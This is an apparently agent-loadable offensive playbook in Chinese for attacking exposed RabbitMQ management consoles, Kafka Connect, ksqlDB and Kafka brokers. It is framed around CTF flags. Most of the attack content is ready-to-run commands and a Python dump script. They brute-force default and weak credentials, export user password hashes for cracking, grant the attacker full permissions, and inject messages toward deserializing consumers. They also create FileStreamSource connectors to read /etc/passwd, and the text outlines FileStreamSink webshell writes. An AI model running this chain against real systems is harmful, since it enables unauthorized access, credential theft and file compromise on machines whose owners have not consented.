---
title: RabbitMQ 与 Kafka Connect 管理面：15672 默认口令、definitions 导出与 Connector 配置注入
categories: ["web"]
topics: ["RabbitMQ management API", "guest/guest 与 loopback_users", "/api/definitions 导出", "Kafka Connect REST", "FileStreamSource 任意读", "KSQLDB DEFINE"]
signals: ["15672 RabbitMQ 管理台", "/api/overview", "/api/definitions", "8083 /connectors", "/connector-plugins", "8088 /ksql"]
load_when: 目标暴露 15672 管理台、8083 Kafka Connect、8088 ksqlDB，或响应含 RabbitMQ/Kafka 特征时加载
---

# RabbitMQ 与 Kafka Connect 管理面：15672 默认口令、definitions 导出与 Connector 配置注入

> **适用版本**：RabbitMQ 3.8–4.x（management 插件）；Kafka Connect 2.x–3.x；ksqlDB 5.x–7.x；Kafka Broker 2.x–3.x
> **最后更新**：2026-12-06
> **覆盖**：RabbitMQ 管理台默认口令与 loopback 限制、definitions/users 导出、CVE-2021-22116 与 CVE-2023-46118、Kafka Connect 的 connector 增删改与 FileStream/JDBC 利用、ksqlDB DEFINE、9092 未授权读消息
> **参考**：见文末「参考来源」；与 `web-springboot-kafka-rabbit-deser.md` 的边界：那边讲反序列化 gadget，这里讲管理面与配置注入

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

两类目标：**RabbitMQ（15672 管理台 + 5672 AMQP）** 与 **Kafka 生态（9092 broker、8083 Connect、8088 ksqlDB、8081/8082 schema registry）**。判型靠 JSON 结构：RabbitMQ 的响应顶层是 `rabbitmq_version`/`cluster_name`/`management_version`；Kafka Connect 的顶层是 `version`/`commit`，列表端点是裸数组。

第一信号：
1. RabbitMQ：`/api/overview` 回 `{"management_version":"3.12.x","rabbitmq_version":"3.12.x","cluster_name":"rabbit@..."}`；`/` 重定向到 `/#/` 的 Ember 管理台。
2. Kafka Connect：`/connectors` 回 `[]` 或 `["name"]`；`/connector-plugins` 列出所有已装插件（含 `FileStreamSource`/`FileStreamSink` 就说明可利用）。
3. ksqlDB：`/info` 回 `{"KsqlServerInfo":{"version":"7.x","kafkaClusterId":"..."}}`；`/healthcheck` 回 `{"isHealthy":true}`。
4. Broker：9092 可 TCP 连上且 `kafka-topics.sh --list` 能跑；或 2181（ZK，老版本）暴露。

```bash
T=10.0.0.10
for p in 5672 5671 15672 15674 1883 61613 9092 8083 8088 8081 2181; do timeout 2 bash -c "echo >/dev/tcp/$T/$p" 2>/dev/null && echo "[+] $p"; done
curl -s -o /dev/null -w 'rmq=%{http_code}\n' "http://$T:15672/api/overview"
curl -s -u guest:guest "http://$T:15672/api/overview" | head -c 400
curl -s "http://$T:8083/connectors"; curl -s "http://$T:8083/connector-plugins" | head -c 300
curl -s "http://$T:8088/info"; curl -s "http://$T:8088/healthcheck"

```

| 现象 | 推断 |
| --- | --- |
| `/api/overview` 401 且 body 是 JSON `{"error":"not_authorised"}` | 管理台活着，缺凭据；试 `guest/guest` 与常见弱口令 |
| `guest/guest` 回 401 但服务正常 | 要么改过密码，要么在远程（loopback 限制）——注意区分 |
| `/api/overview` 200 且 `guest` 可读 | 管理台鉴权已破，`/api/definitions` 直接全量导出 |
| `/api/definitions` 含 `users[].password_hash` | 可离线爆破，`tags` 为 `administrator` 的是最高权 |
| `/connectors` 200 且 `/connector-plugins` 有 FileStream | Kafka Connect 未鉴权，可任意读写文件 |
| `/connectors/<n>/config` 含 `connection.password` | 数据库口令明文，直接横向 |
| `/ksql` 200 | 可用 `DEFINE`/`CREATE SOURCE CONNECTOR` 走同一 RCE 面 |

## 核心知识点

### 1. RabbitMQ 的 `guest/guest` 与 `loopback_users`：两个独立开关

`guest` 是出厂账号，但 RabbitMQ 有一条更细的限制：**`loopback_users = guest`**——即只允许从 **localhost** 登录。这造成三种常见误判：

- 直接远程打 `guest/guest` → 401，就以为"密码改过了"，其实是被 loopback 拦。
- 目标前面有 nginx/HAProxy 反代到 `127.0.0.1:15672` → 源地址变成 127.0.0.1，**`guest/guest` 直接可用**。这在容器/ingress 环境里极其常见。
- 运维显式设 `loopback_users = none` → 远程可用。

所以判定顺序是：先看是不是反代（`Via`/`X-Forwarded-For`/响应头 `Server: nginx`），再决定要不要继续试 guest。管理台认证是 HTTP Basic，`GET /api/whoami` 返回 `{"name":"guest","tags":["administrator"],...}` 是最干净的验证。

### 2. `/api/definitions`：一次导出整个 broker

`GET /api/definitions` 返回全量：`vhosts`、`users`（含 `password_hash`、`hashing_algorithm`、`tags`）、`permissions`、`queues`、`exchanges`、`bindings`、`policies`、`parameters`。它本来是运维做备份的接口，对攻击者等于：

- **用户与权限矩阵**：找 `tags: ["administrator"]`、找哪些 vhost 可写。
- **password_hash**：`rabbit_password_hashing_sha256` 是加盐 sha256（`base64(salt+hash)`），可离线跑字典；老版本 `rabbit_password_hashing_md5`。
- **参数（parameters）**：`federation-upstream`、`shovel`、`amqp10`、`*_uri` 里常直接写着别的 broker/AMQP 地址与凭据。
- **policies**：`ha-mode`、`dead-letter-exchange` 说明消息流向，便于找"死信里藏 flag"的题。

```bash
curl -s -u guest:guest "http://$T:15672/api/definitions" -o def.json
jq -r '.users[] | [.name, .tags|join(","), .password_hash] | @tsv' def.json
jq -r '.parameters[]? | [.component, .name, (.value|tostring)] | @tsv' def.json
```

### 3. 管理 API 的写面：publish 与 get

比"读"更值钱的是"写"：

- `POST /api/exchanges/<vhost>/<name>/publish` 带 `{"properties":{},"routing_key":"k","payload":"...","payload_encoding":"string"}` 可直接投递任意消息 → 若下游消费者反序列化，就是 `web-springboot-kafka-rabbit-deser.md` 里的 gadget 入口（**两篇的接缝就在这**）。
- `POST /api/queues/<vhost>/<name>/get` 带 `{"count":10,"ackmode":"ack_requeue_true","encoding":"auto"}` 可读取队列消息 —— CTF 里 flag 常就在某个队列里。
- `PUT /api/permissions/<vhost>/<user>` 可给自己加 `administrator` 权限（需要已有 `administrator` 或 `policymaker` 以上）。

### 4. 两个 CVE 的定位

- **CVE-2021-22116**：AMQP 1.0 客户端连接端点输入校验不当导致 DoS，**3.8.16 之前所有版本**受影响，CVSS 7.5。它是"打崩 broker"而非 RCE，CTF 里一般不用（会毁现场）。
- **CVE-2023-46118**：HTTP API **未限制请求体大小**，超大 body 造成内存耗尽 / DoS，CVSS 4.9。同样只做拒绝服务用；写报告时别把它写成 RCE。

真正的"拿权"路径永远是：默认口令 → definitions 导出 → publish/get 与插件面。

### 5. Kafka Connect：REST 面就是"任意代码/文件"的 API

Kafka Connect 的 REST（默认 8083）在**未启用 `rest.extension.classes` 与认证**时完全开放，核心端点：

| 端点 | 方法 | 价值 |
| --- | --- | --- |
| `/connectors` | GET | 列出所有 connector |
| `/connectors/<name>/config` | GET | **connector 配置，常含 `connection.password`/`connection.user`** |
| `/connectors/<name>/config` | PUT | 改配置（含 connector.class），可换成任意插件 |
| `/connectors` | POST | 新建 connector |
| `/connector-plugins` | GET | 可用插件清单（决定能不能 FileStream/JDBC） |
| `/connectors/<name>/status`、`/tasks` | GET | 任务状态与报错（报错常回显路径与权限信息） |
| `/admin/loggers` | PUT | 改日志级别，配合日志注入做信息外带 |

**FileStreamSource**：从**任意本地文件**读行 → 写入 topic。攻击者建一个 source connector 指向 `/etc/passwd` 或 `/var/lib/.../flag`，再用 consumer 读该 topic，即"任意文件读"。
**FileStreamSink**：把 topic 内容写进**任意本地文件**。配合往 topic 里写 JSP/PHP 内容，即可在 Connect 所在机器上写 webshell（需目标 web 根可写）。
**JdbcSourceConnector**：用配置里的 DB 凭据做数据抽取，也能反向验证凭据是否有效。

```json
PUT /connectors/ctf/config
{
  "connector.class": "org.apache.kafka.connect.file.FileStreamSourceConnector",
  "tasks.max": "1",
  "file": "/etc/passwd",
  "topic": "ctf_leak"
}
```

### 6. ksqlDB 与裸 Broker

- **ksqlDB（8088）**：`POST /ksql` 带 `{"ksql":"SHOW TOPICS;","streamsProperties":{}}` 执行 KSQL 语句。高价值语句：`DEFINE`/`CREATE STREAM ... WITH (kafka_topic='...')` 可直接读 topic；`CREATE SOURCE CONNECTOR c WITH ('connector.class'='...','file'='...')` 则在 ksqlDB 进程内创建 connector——**等价于 Kafka Connect 的利用面**，很多环境只加固了 8083 却没管 8088。
- **裸 Broker（9092）**：无认证（`listeners=PLAINTEXT://`）时，`kafka-topics.sh --list` 列全部 topic，`kafka-console-consumer.sh --topic <t> --from-beginning` 直读消息；`kafka-configs.sh --describe --entity-type topics` 看保留策略。9092 上的消息常常就是业务明文（订单、日志、凭据同步）。

## 攻击链与解题流程

### Step 1 判型与认证状态

**目的**：确认是 RabbitMQ 管理台、Kafka Connect 还是裸 broker，并判定是否需要凭据。

**命令**：

```bash
curl -s -i "http://$T:15672/api/overview" | head -12; curl -s "http://$T:8083/connectors"
curl -s "http://$T:8088/info"; curl -s "http://$T:8088/healthcheck"
curl -s -i "http://$T:15672/api/whoami" -u guest:guest | tail -3
```

**失败分支**：
- 15672 回 302 到 `https://`：管理台只开 TLS，换 `https://` 与 15671。
- `/api/*` 全 404：管理台插件没启用（只有 AMQP），转 5672 与 `rabbitmqctl`。
- 8083 回 404 但根路径有 UI：Connect 装在子路径或没起 standalone，看 `/connectors` 的重定向。

### Step 2 破 RabbitMQ 管理台认证

**目的**：拿到任一可登录账号，最好是 administrator。

**命令**：

```bash
curl -s "http://$T:15672/api/whoami" -u guest:guest
curl -s -X POST "http://$T:15672/api/overview" -u guest:guest -d '{}' | head -c 200
# 常见弱口令轮询
for c in guest:guest admin:admin admin:Admin123 rabbit:rabbit user:password; do
  u=${c%%:*}; p=${c#*:}; code=$(curl -s -o /dev/null -w '%{http_code}' "http://$T:15672/api/whoami" -u "$u:$p"); echo "$c -> $code"
done
```

**失败分支**：
- 全部 401 但服务正常：确认是否经反代（源 IP 不是 127.0.0.1），或 loopback 限制生效，转 Step 3 从不需认证的端口入手。
- 返回 401 且 body 是 HTML 登录页：路径不是 API，改用 `/api/overview`。
- 拿到只读账号：`/api/definitions` 可能仍可读（取决于 tag），先试。

### Step 3 导 definitions 并提权

**目的**：一次拿全量配置、用户 hash 与可写 vhost，必要时给自己加权限。

**命令**：

```bash
curl -s -u "$U:$P" "http://$T:15672/api/definitions" -o /tmp/def.json
jq -r '.users[] | [.name,(.tags|join(",")),.password_hash] | @tsv' /tmp/def.json
jq -r '.vhosts[].name' /tmp/def.json
# 已有 administrator/policymaker 时给自己补权限
curl -s -u "$U:$P" -X PUT "http://$T:15672/api/permissions/%2F/$U" -H 'Content-Type: application/json' \
  -d '{"configure":".*","write":".*","read":".*"}'
```

**失败分支**：
- `/api/definitions` 403：账号只有 monitoring tag，转 `/api/queues`、`/api/exchanges` 逐项读。
- hash 是 md5 形态：字典打不动就放弃爆破，改从 credentials 泄露面找明文。

### Step 4 读队列 / 投消息

**目的**：拿 CTF 的 flag（常在队列消息里），或给下游消费者投毒。

**命令**：

```bash
curl -s -u "$U:$P" "http://$T:15672/api/queues" | jq -r '.[] | "\(.vhost)\t\(.name)\t\(.messages)"'
curl -s -u "$U:$P" -X POST "http://$T:15672/api/queues/%2F/ctf/get" -H 'Content-Type: application/json' \
  -d '{"count":20,"ackmode":"ack_requeue_true","encoding":"auto"}' | jq -r '.[].payload'
curl -s -u "$U:$P" -X POST "http://$T:15672/api/exchanges/%2F/amq.default/publish" -H 'Content-Type: application/json' \
  -d '{"properties":{},"routing_key":"ctf","payload":"test","payload_encoding":"string"}'
```

**失败分支**：
- `get` 回 405/404：默认 exchange 不能直接 get，必须指定队列名，且 vhost 要 URL 编码（`%2F` for `/`）。
- 队列 `messages: 0`：flag 在别的 vhost，遍历 `/api/queues?columns=...` 全量。
- publish 报 `NO_ROUTE`：routing_key 与绑定不匹配，先看 `/api/bindings`。

### Step 5 Kafka Connect 配置注入

**目的**：用未鉴权的 REST 建 FileStreamSource 读文件，或改现有 connector 的 `file` 指向 flag。

**命令**：

```bash
curl -s "http://$T:8083/connector-plugins" | jq -r '.[].class'
curl -s "http://$T:8083/connectors" ; curl -s "http://$T:8083/connectors/app-db/config" | jq .
curl -s -X PUT "http://$T:8083/connectors/ctf_leak/config" -H 'Content-Type: application/json' -d '{
  "connector.class":"org.apache.kafka.connect.file.FileStreamSourceConnector",
  "tasks.max":"1","file":"/etc/passwd","topic":"ctf_leak"}'
curl -s "http://$T:8083/connectors/ctf_leak/status" | jq .
kafka-console-consumer.sh --bootstrap-server "$T:9092" --topic ctf_leak --from-beginning --max-messages 5
```

**失败分支**：
- PUT 回 400 且提示 `Connector config failed`：`file` 路径不存在或不可读，换 `/etc/hostname` 试通。
- 无 `FileStreamSource` 插件：`/connector-plugins` 只看得到 JDBC/S3 等，改用 JdbcSource 验证凭据或找其它可写插件。
- 建了但 status 是 `FAILED`：看 `trace` 字段，通常是 topic 不存在（先 `kafka-topics.sh --create`）。

### Step 6 裸 Broker / ksqlDB 收尾

**目的**：没有 Connect 时，直接从 broker 读消息；或从 ksqlDB 建 connector 走同一面。

**命令**：

```bash
kafka-topics.sh --bootstrap-server "$T:9092" --list
kafka-console-consumer.sh --bootstrap-server "$T:9092" --topic orders --from-beginning --max-messages 20
curl -s -X POST "http://$T:8088/ksql" -H 'Content-Type: application/json' \
  -d '{"ksql":"SHOW TOPICS;","streamsProperties":{}}'
curl -s -X POST "http://$T:8088/ksql" -H 'Content-Type: application/json' \
  -d '{"ksql":"CREATE SOURCE CONNECTOR c WITH (\"connector.class\"=\"FileStreamSource\",\"file\"=\"/etc/passwd\",\"topic\"=\"ctf_leak\");","streamsProperties":{}}'
```

**失败分支**：
- `kafka-topics.sh` 卡住/超时：broker 只开 SASL/SSL，加 `--command-config client.properties`。
- ksqlDB 回 `Statement type not supported`：版本不支持 `CREATE SOURCE CONNECTOR`，改用 `DEFINE`/`CREATE STREAM` 读 topic。
- topic 是 `__consumer_offsets` 等内部 topic：跳过，找业务 topic。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `loopback_users = none` | 运维显式放开 | 远程即用 guest，无需反代 |
| definitions 导出 | 任意可读账号 | 含 users/password_hash/parameters |
| publish 投毒 | 有 write 权限 | 下游消费者反序列化即 RCE（接 springboot 反序列化篇） |
| 队列直读 flag | 有 read 权限 | `/api/queues/<vhost>/<name>/get` |
| 自加权限 | 已是 policymaker | `PUT /api/permissions/...` |
| Connect 任意读 | 8083 未鉴权 + FileStreamSource | source connector 指向任意文件 |
| Connect 凭据读 | 已有 connector | `/config` 里的 `connection.password` |
| ksqlDB 旁路 | 8088 未鉴权 | `CREATE SOURCE CONNECTOR` 等价 8083 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl + jq | ≥7.68 / 1.6 | 管理 API 探测与 JSON 解析 | vhost `/` 要编码成 `%2F` |
| kafka-topics.sh | ≥2.8 | 列/建 topic | 在 Kafka bin 目录下 |
| kafka-console-consumer.sh | ≥2.8 | 读消息 | `--from-beginning` 才读历史 |
| rabbitmqadmin | 与 broker 同版 | 导 definitions、get 队列 | python 版，需 `--username` |
| kafkacat / kcat | ≥1.7 | 轻量消费与元数据 | `-L` 看 broker 信息 |
| nuclei | ≥3.0 | Kafka Connect 未授权模板 | 快速判定 8083 |

**脚本 1：RabbitMQ 管理台全量取证**

```python
#!/usr/bin/env python3
"""RabbitMQ 管理 API 取证：python3 rmq_dump.py 10.0.0.10:15672 guest guest"""
import sys, json, base64, urllib3, requests
urllib3.disable_warnings()
HOST, U, P = sys.argv[1], sys.argv[2], sys.argv[3]
B = f"http://{HOST}/api"; A = (U, P); S = requests.Session(); S.auth = A; S.timeout = 10

def j(path, **kw):
    r = S.get(B + path, **kw)
    return r.json() if r.ok and r.text.strip()[:1] in "[{" else None

who = j("/whoami")
if not who:
    print("[-] 认证失败：确认是否经反代（源 IP 变成 127.0.0.1 才能用 guest/guest）")
    sys.exit(1)
print("[+] whoami:", who.get("name"), who.get("tags"))

ov = j("/overview") or {}
print("[+] version:", ov.get("rabbitmq_version"), "cluster:", ov.get("cluster_name"))

d = j("/definitions") or {}
for u in d.get("users", []):
    print("  user", u.get("name"), u.get("tags"), (u.get("password_hash") or "")[:24])
for p in d.get("parameters", []):
    print("  param", p.get("component"), p.get("name"), str(p.get("value"))[:120])

for q in j("/queues") or []:
    vhost, name, n = q.get("vhost"), q.get("name"), q.get("messages")
    print(f"  queue {vhost}/{name} msgs={n}")
    if n:
        got = S.post(f"{B}/queues/{requests.utils.quote(vhost, safe='')}/{name}/get",
                     json={"count": 5, "ackmode": "ack_requeue_true", "encoding": "auto"}).json()
        for m in got:
            print("    >", (m.get("payload") or "")[:160])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 远程 `guest/guest` 401 就判"改了密码" | 其实是 loopback 拦 | 看是否经反代；`/api/whoami` 响应区分 401 与 HTML |
| vhost `/` 未编码 | 404/500 | 路径里写 `%2F` |
| `get` 打在 exchange 上 | 405 | 只有 `/api/queues/<vhost>/<name>/get` |
| 把 CVE-2023-46118 当 RCE | 报告方向错 | 它是 DoS（CVSS 4.9） |
| 把 CVE-2021-22116 当可利用 | 打崩现场 | 它只导致 AMQP 1.0 连接 DoS |
| Connect 建了 connector 但读不到 | status FAILED | 看 `status.trace`，多为 topic 不存在或文件不可读 |
| 用 POST 建已存在 connector | 409 | 用 `PUT /connectors/<name>/config` 覆盖 |
| 以为 8083 有鉴权就全安全 | 8088/ksqlDB 未加固 | 同一套 `CREATE SOURCE CONNECTOR` 可绕 |

## 进阶方向

- **死信与 shovel 链路**：definitions 里的 `dead-letter-exchange`、`shovel`、`federation-upstream` 描述消息流向，CTF 的"flag 在 DLQ"题基本靠这张图。
- **Connect 的 SMT 与 converter**：`transforms` 里可挂 `ReplaceField`/`InsertField` 做字段注入，配合 sink 能改写入文件内容，是 Webshell 写入的稳定手法。
- **Schema Registry 面**：8081 的 `/subjects` 与 `/schemas/ids/<id>` 常泄露完整 schema 与默认值（含测试期凭据）。
- **管理面到代码执行**：RabbitMQ `publish` + 下游 `ObjectInputStream` 是经典组合，与反序列化篇配合可把"读配置"升级为"打业务进程"。

## 参考来源

1. RabbitMQ 官方文档：Management Plugin 与 HTTP API（`/api/overview`、`/api/definitions`、`/api/queues/.../get`） — https://www.rabbitmq.com/docs/management （访问于 2026-12-06）
2. RabbitMQ 官方文档：Access Control（`loopback_users` 与 `guest` 默认限制） — https://www.rabbitmq.com/docs/access-control （访问于 2026-12-06）
3. NVD：CVE-2021-22116（AMQP 1.0 连接端点 DoS，3.8.16 前，CVSS 7.5） — https://nvd.nist.gov/vuln/detail/CVE-2021-22116 （访问于 2026-12-06）
4. NVD：CVE-2023-46118（HTTP API 未限制请求体大小，DoS，CVSS 4.9） — https://nvd.nist.gov/vuln/detail/CVE-2023-46118 （访问于 2026-12-06）
5. Apache Kafka 官方文档：Connect REST API（`/connectors`、`/connectors/<name>/config`、`/connector-plugins`） — https://kafka.apache.org/documentation/#connect_rest （访问于 2026-12-06）
6. Apache Kafka 官方文档：Kafka Connect 与 FileStream 连接器（`FileStreamSource`/`FileStreamSink`） — https://kafka.apache.org/documentation/#connect_plugins （访问于 2026-12-06）
7. ksqlDB 官方文档：REST API 与 `CREATE SOURCE CONNECTOR` — https://docs.ksqldb.io/en/latest/developer-guide/ksqldb-rest-api/ （访问于 2026-12-06）
